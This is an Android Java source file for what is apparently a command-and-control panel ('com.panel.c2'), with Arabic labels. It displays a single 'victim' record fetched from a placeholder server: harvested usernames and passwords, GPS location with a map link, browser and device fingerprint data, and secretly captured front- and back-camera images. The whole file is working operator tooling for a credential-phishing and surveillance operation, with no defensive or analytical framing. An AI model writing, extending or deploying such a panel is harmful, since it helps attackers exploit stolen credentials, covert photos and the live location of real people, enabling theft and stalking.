package com.panel.c2;

import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    private static final String SERVER = "https://your-server.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    private TextView vTitle, vTime, vCreds, vLoc, vMeta;
    private ImageView frontImg, backImg;
    private Button mapBtn;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#0D0D0F"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(32, 32, 32, 32);

        // Header
        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        vTitle = new TextView(this);
        vTitle.setText("ضحية");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(22);
        vTitle.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));
        vTime = new TextView(this);
        vTime.setTextColor(Color.parseColor("#8E8E93"));
        vTime.setTextSize(12);
        header.addView(vTitle);
        header.addView(vTime);
        root.addView(header);

        // Images card
        LinearLayout imgCard = makeCard();
        imgCard.addView(makeLabel("الصور"));
        LinearLayout imgRow = new LinearLayout(this);
        imgRow.setOrientation(LinearLayout.HORIZONTAL);
        frontImg = new ImageView(this);
        frontImg.setLayoutParams(new LinearLayout.LayoutParams(0, 280, 1));
        backImg = new ImageView(this);
        backImg.setLayoutParams(new LinearLayout.LayoutParams(0, 280, 1));
        imgRow.addView(frontImg);
        imgRow.addView(backImg);
        imgCard.addView(imgRow);
        root.addView(imgCard);

        // Creds card
        LinearLayout credsCard = makeCard();
        credsCard.addView(makeLabel("بيانات الاعتماد"));
        vCreds = new TextView(this);
        vCreds.setTextColor(Color.WHITE);
        vCreds.setTextSize(14);
        credsCard.addView(vCreds);
        root.addView(credsCard);

        // Location card
        LinearLayout locCard = makeCard();
        locCard.addView(makeLabel("الموقع"));
        vLoc = new TextView(this);
        vLoc.setTextColor(Color.WHITE);
        vLoc.setTextSize(14);
        locCard.addView(vLoc);
        mapBtn = new Button(this);
        mapBtn.setText("فتح في الخرائط");
        mapBtn.setOnClickListener(v -> openMap());
        locCard.addView(mapBtn);
        root.addView(locCard);

        // Meta card
        LinearLayout metaCard = makeCard();
        metaCard.addView(makeLabel("معلومات الجهاز"));
        vMeta = new TextView(this);
        vMeta.setTextColor(Color.WHITE);
        vMeta.setTextSize(13);
        metaCard.addView(vMeta);
        root.addView(metaCard);

        scroll.addView(root);
        setContentView(scroll);

        load();
    }

    private LinearLayout makeCard() {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackgroundColor(Color.parseColor("#1C1C1E"));
        card.setPadding(28, 28, 28, 28);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, 0, 24);
        card.setLayoutParams(lp);
        return card;
    }

    private TextView makeLabel(String text) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(Color.parseColor("#0A84FF"));
        tv.setTextSize(14);
        tv.setPadding(0, 0, 0, 16);
        return tv;
    }

    private void load() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                ui.post(() -> render(v));
            } catch (Exception e) {
                ui.post(() -> vTitle.setText("خطأ: " + e.getMessage()));
            }
        }).start();
    }

    private void render(JSONObject v) {
        try {
            vTitle.setText("ضحية " + v.getString("id"));

            long created = v.optLong("created", System.currentTimeMillis());
            vTime.setText(new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                    .format(new Date(created)));

            JSONArray creds = v.optJSONArray("creds");
            StringBuilder cb = new StringBuilder();
            if (creds != null && creds.length() > 0) {
                for (int i = 0; i < creds.length(); i++) {
                    JSONObject c = creds.getJSONObject(i);
                    cb.append("👤 ").append(c.optString("u", "-")).append("\n");
                    cb.append("🔑 ").append(c.optString("p", "-")).append("\n\n");
                }
            } else cb.append("لا توجد بيانات");
            vCreds.setText(cb.toString().trim());

            JSONObject loc = v.optJSONObject("location");
            if (loc != null) {
                vLoc.setText("lat: " + loc.optDouble("lat")
                        + "\nlon: " + loc.optDouble("lon")
                        + "\ndacc: " + loc.optDouble("acc", 0) + "m");
                mapBtn.setVisibility(Button.VISIBLE);
            } else {
                vLoc.setText("لا يوجد موقع");
                mapBtn.setVisibility(Button.GONE);
            }

            JSONArray meta = v.optJSONArray("meta");
            StringBuilder mb = new StringBuilder();
            if (meta != null && meta.length() > 0) {
                JSONObject m = meta.getJSONObject(meta.length() - 1);
                mb.append("UA: ").append(m.optString("ua", "-")).append("\n");
                mb.append("Lang: ").append(m.optString("lang", "-")).append("\n");
                mb.append("Screen: ").append(m.optString("screen", "-")).append("\n");
                mb.append("TZ: ").append(m.optString("tz", "-")).append("\n");
                mb.append("Platform: ").append(m.optString("platform", "-"));
            } else mb.append("لا توجد معلومات");
            vMeta.setText(mb.toString());

            JSONArray frames = v.optJSONArray("frames");
            String lastFront = null, lastBack = null;
            if (frames != null) {
                for (int i = frames.length() - 1; i >= 0; i--) {
                    JSONObject f = frames.getJSONObject(i);
                    String facing = f.optString("facing", "front");
                    if ("front".equals(facing) && lastFront == null) lastFront = f.getString("file");
                    if ("back".equals(facing) && lastBack == null) lastBack = f.getString("file");
                    if (lastFront != null && lastBack != null) break;
                }
            }
            if (lastFront != null) loadImage(lastFront, frontImg);
            if (lastBack != null) loadImage(lastBack, backImg);
        } catch (Exception e) { e.printStackTrace(); }
    }

    private void loadImage(String file, ImageView target) {
        new Thread(() -> {
            try {
                byte[] data = httpGetBytes(SERVER + "/frame/" + file);
                ui.post(() -> target.setImageBitmap(
                        BitmapFactory.decodeByteArray(data, 0, data.length)));
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    private void openMap() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                JSONObject loc = v.optJSONObject("location");
                if (loc == null) return;
                double lat = loc.optDouble("lat");
                double lon = loc.optDouble("lon");
                ui.post(() -> {
                    Uri uri = Uri.parse("geo:" + lat + "," + lon + "?q=" + lat + "," + lon);
                    startActivity(new android.content.Intent(
                            android.content.Intent.ACTION_VIEW, uri));
                });
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        java.io.BufferedReader r = new java.io.BufferedReader(
                new java.io.InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private byte[] httpGetBytes(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        InputStream in = c.getInputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        in.close();
        return b.toByteArray();
    }
}